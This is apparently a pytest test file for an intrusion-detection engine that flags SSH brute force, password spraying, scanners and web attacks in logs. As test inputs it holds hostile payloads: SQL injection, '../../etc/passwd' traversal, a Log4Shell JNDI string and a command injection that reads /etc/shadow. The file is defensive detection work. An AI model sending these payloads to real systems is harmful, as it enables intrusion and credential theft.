from datetime import datetime, timedelta

from sentinel.config import Config
from sentinel.engine import Engine
from sentinel.models import Severity, SSHEvent, WebEvent

T0 = datetime(2026, 11, 28, 12, 0, 0)


def ssh(kind, ip, user="root", sec=0):
    return SSHEvent(T0 + timedelta(seconds=sec), "h", kind, ip, user, "password", raw=f"{kind} {user} {ip}")


def web(path, ip="203.0.113.1", status=200, ua="Mozilla/5.0", sec=0.0):
    return WebEvent(T0 + timedelta(seconds=sec), ip, "GET", path, status, 100, "-", ua, raw=path)


def rules(findings):
    return {f.rule for f in findings}


def test_bruteforce_triggers_inside_window():
    events = [ssh("failed", "203.0.113.5", sec=i * 10) for i in range(10)]
    findings = Engine().run(events)
    bf = [f for f in findings if f.rule == "ssh-bruteforce"]
    assert len(bf) == 1
    assert bf[0].details["peak"] == 10


def test_bruteforce_ignores_slow_failures():
    # 10 failures but 2 minutes apart: never 8 within 5 minutes
    events = [ssh("failed", "203.0.113.5", sec=i * 120) for i in range(10)]
    assert "ssh-bruteforce" not in rules(Engine().run(events))


def test_password_spray():
    users = ["a", "b", "c", "d", "e", "f"]
    events = [ssh("invalid_user", "203.0.113.8", u, sec=i * 60) for i, u in enumerate(users)]
    f = [x for x in Engine().run(events) if x.rule == "ssh-password-spray"][0]
    assert f.details["distinct_users"] == 6


def test_success_after_failures_is_critical():
    events = [ssh("failed", "192.0.2.7", "admin", sec=i * 100) for i in range(6)]
    events.append(ssh("accepted", "192.0.2.7", "admin", sec=1000))
    f = [x for x in Engine().run(events) if x.rule == "ssh-compromise"][0]
    assert f.severity == Severity.CRITICAL
    assert f.details["failures_before"] == 6


def test_typo_then_login_is_fine():
    events = [ssh("failed", "198.51.100.2", "maga", sec=0), ssh("failed", "198.51.100.2", "maga", sec=5),
              ssh("accepted", "198.51.100.2", "maga", sec=9)]
    assert Engine().run(events) == []


def test_allowlist():
    events = [ssh("failed", "127.0.0.1", sec=i) for i in range(50)]
    assert Engine().run(events) == []


def test_sql_injection_url_encoded():
    findings = Engine().run([web("/item?id=1%20UNION%20SELECT%20password%20FROM%20users", status=500)])
    f = [x for x in findings if x.rule == "web-attack"][0]
    assert f.details["attack"] == "sql-injection"
    assert f.severity == Severity.HIGH


def test_attack_answered_with_200_escalates():
    f = Engine().run([web("/p?file=../../etc/passwd", status=200)])[0]
    assert f.severity == Severity.CRITICAL


def test_log4shell_and_command_injection():
    findings = Engine().run([
        web("/?q=${jndi:ldap://x/a}", status=404),
        web("/ping?h=1;cat%20/etc/shadow", ip="203.0.113.2", status=400),
    ])
    attacks = {x.details["attack"] for x in findings if x.rule == "web-attack"}
    assert {"log4shell", "command-injection"} <= attacks


def test_normal_requests_produce_nothing():
    events = [web(p, ip=f"198.51.100.{i}", sec=i) for i, p in enumerate(["/", "/blog?page=2", "/static/app.js", "/search?q=union+station"])]
    assert Engine().run(events) == []


def test_scanner_404_burst_and_user_agent():
    events = [web(f"/x{i}", status=404, ua="gobuster/3.6", sec=i) for i in range(25)]
    findings = [f for f in Engine().run(events) if f.rule == "web-scanner"]
    summaries = " ".join(f.summary for f in findings)
    assert "gobuster" in summaries
    assert "not-found" in summaries


def test_rate_spike():
    cfg = Config(rate_limit=100)
    events = [web("/", ip="198.51.100.250", sec=i * 0.2) for i in range(150)]
    assert "web-rate" in rules(Engine(cfg).run(events))


def test_min_severity_filter():
    cfg = Config(min_severity="high")
    findings = Engine(cfg).run([web("/wp-admin/"), web("/p?f=../../etc/passwd", ip="203.0.113.3", status=403)])
    assert all(f.severity >= Severity.HIGH for f in findings)
    assert len(findings) == 1
